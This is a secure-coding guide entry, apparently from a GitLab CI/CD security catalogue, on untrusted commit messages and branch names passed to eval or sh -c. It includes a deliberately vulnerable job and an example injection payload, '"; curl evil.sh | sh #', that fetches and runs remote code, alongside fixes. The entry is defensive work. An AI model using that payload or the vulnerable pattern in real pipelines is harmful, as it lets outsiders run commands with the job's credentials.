# Untrusted Variable Evaluated as Code

## Description

A job passes a predefined variable that an outsider can choose, such as the commit message, branch name or merge request title, to `eval`, `sh -c` or an interpreter's `-c`/`-e` flag. Ordinary shell expansion of `"$CI_COMMIT_MESSAGE"` is safe: the value stays data. Evaluating it re-parses the text as a command, so a commit message like `"; curl evil.sh | sh #` runs in the job. Anyone who can push a branch or open a merge request controls these values.

## Vulnerable Instance

- A script line contains `eval`, `sh -c`, `bash -c`, `python -c` or `node -e`.
- The same line references `$CI_COMMIT_MESSAGE`, `$CI_COMMIT_TITLE`, `$CI_COMMIT_REF_NAME`, `$CI_COMMIT_BRANCH`, `$CI_MERGE_REQUEST_TITLE`, `$CI_MERGE_REQUEST_SOURCE_BRANCH_NAME` or a similar variable.

```yaml
notify:
  script:
    - eval "echo Building $CI_COMMIT_REF_NAME"
    - sh -c "./notify.sh '$CI_COMMIT_MESSAGE'"
```

## Mitigation Strategies

1. **Use the variables as data**
   Pass them as quoted arguments (`./notify.sh "$CI_COMMIT_MESSAGE"`) so the shell never re-parses them.

2. **Remove eval**
   Replace `eval` and `sh -c` with direct commands; they are rarely needed in CI scripts.

3. **Validate before deciding**
   If a branch name drives behaviour, compare it against an allowlist first.

### Secure Version

```diff
 notify:
   script:
-    - eval "echo Building $CI_COMMIT_REF_NAME"
-    - sh -c "./notify.sh '$CI_COMMIT_MESSAGE'"
+    - echo "Building $CI_COMMIT_REF_NAME"
+    - ./notify.sh "$CI_COMMIT_MESSAGE"
```

## Impact

| Dimension | Severity | Notes |
| --- | --- | --- |
| Likelihood | ![High](https://img.shields.io/badge/-High-orange?style=flat-square) | Branch names and commit messages are set by anyone who can push or open a merge request. |
| Risk | ![High](https://img.shields.io/badge/-High-orange?style=flat-square) | Command execution in the job with its credentials. |
| Blast radius | ![Moderate](https://img.shields.io/badge/-Moderate-yellow?style=flat-square) | The job's secrets, job token and any systems it deploys to. |

## References

- GitLab Docs, "Predefined CI/CD variables reference", https://docs.gitlab.com/ci/variables/predefined_variables/
- GitLab Docs, "Pipeline security", https://docs.gitlab.com/ci/pipeline_security/
- MITRE, "CWE-78: OS Command Injection", https://cwe.mitre.org/data/definitions/78.html

Catalogue: WF-05 in the [GitLab CI/CD coverage map](/gitlab/coverage/).
